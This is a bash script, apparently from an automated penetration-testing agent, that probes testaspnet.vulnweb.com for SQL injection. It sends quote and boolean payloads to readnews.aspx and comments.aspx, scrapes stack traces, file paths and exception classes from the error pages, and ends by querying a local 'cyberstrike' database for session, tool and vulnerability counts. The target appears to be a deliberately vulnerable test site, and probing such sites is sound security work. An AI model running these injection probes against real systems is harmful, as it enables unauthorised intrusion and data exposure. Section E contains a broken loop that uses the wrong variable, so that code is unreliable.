set +e
U="http://testaspnet.vulnweb.com"
T() { curl -s -o /tmp/o.bin -w '%{http_code}|%{size_download}' --max-time 20 "$1"; }

echo "=== A. readnews baseline and error probes ==="
for p in "1" "1'" "1''" "1%20and%201=1" "1%20and%201=2" "1)" "999999"; do
  r=$(T "$U/readnews.aspx?id=$p")
  code=${r%|*}; size=${r#*|}
  err=$(grep -c 'HttpUnhandledException\|SqlException\|Stack Trace' /tmp/o.bin 2>/dev/null)
  printf '  id=%-16s code=%s size=%-6s errorpage=%s\n' "$p" "$code" "$size" "$err"
done

echo
echo "=== B. is it SQL or just error? look for DB error text ==="
curl -s -G --data-urlencode "id=1'" "$U/readnews.aspx" --max-time 20 | tr -d '\r' \
  | grep -oiE 'SqlException|System.Data[.A-Za-z]*|OleDb|OdbcException|Incorrect syntax|Unclosed quotation|System.Data.SqlClient' | sort -u | head -6

echo
echo "=== C. comments.aspx differential ==="
for p in "1" "1%20and%201=1" "1%20and%201=2"; do
  r=$(T "$U/comments.aspx?id=$p"); printf '  id=%-16s %s\n' "$p" "$r"
done

echo
echo "=== D. STACK TRACE CONTENT (real finding = info disclosure) ==="
curl -s -G --data-urlencode "id=1'" "$U/readnews.aspx" --max-time 20 | tr -d '\r' \
  | grep -oE '[A-Za-z]:\\\\[^<]{5,70}' | sort -u | head -6
echo "--- exception class ---"
curl -s -G --data-urlencode "id=1'" "$U/readnews.aspx" --max-time 20 | tr -d '\r' \
  | grep -oE '\[[A-Za-z.]+Exception\]' | sort -u | head -5

echo
echo "=== E. which ids give error page (blind diff via error) ==="
for id in 0 -1 1 2 100; do
  r=$(T "$U/readnews.aspx?id=$p"); :;
  r=$(T "$U/readnews.aspx?id=$p")
done
for p in 0 1 2 5 999; do
  r=$(T "$U/readnews.aspx?id=$p")
  size=${r#*|}
  err=$(grep -c 'HttpUnhandledException' /tmp/o.bin 2>/dev/null)
  printf '  id=%-6s size=%-6s errpage=%s\n' "$p" "$size" "$err"
done

echo
echo "=== MISSION NOW ==="
D=/root/.local/share/cyberstrike/cyberstrike.db
S=$(sqlite3 -noheader "$D" "select id from session order by time_created desc limit 1;")
echo "session=$S runners=$(pgrep -fc cs-run.sh) load=$(cut -d' ' -f1 /proc/loadavg)"
timeout 10 sqlite3 -cmd ".timeout 3000" "$D" "select count(*) from part where session_id='$S' and json_extract(data,'\$.type')='tool';" | sed 's/^/tools=/'
timeout 10 sqlite3 -cmd ".timeout 3000" "$D" "select 'vulns='||count(*) from vulnerability where session_id='$S';"
find /root/engagements -type f -name 'poc_*' -printf '%s %p\n' 2>/dev/null
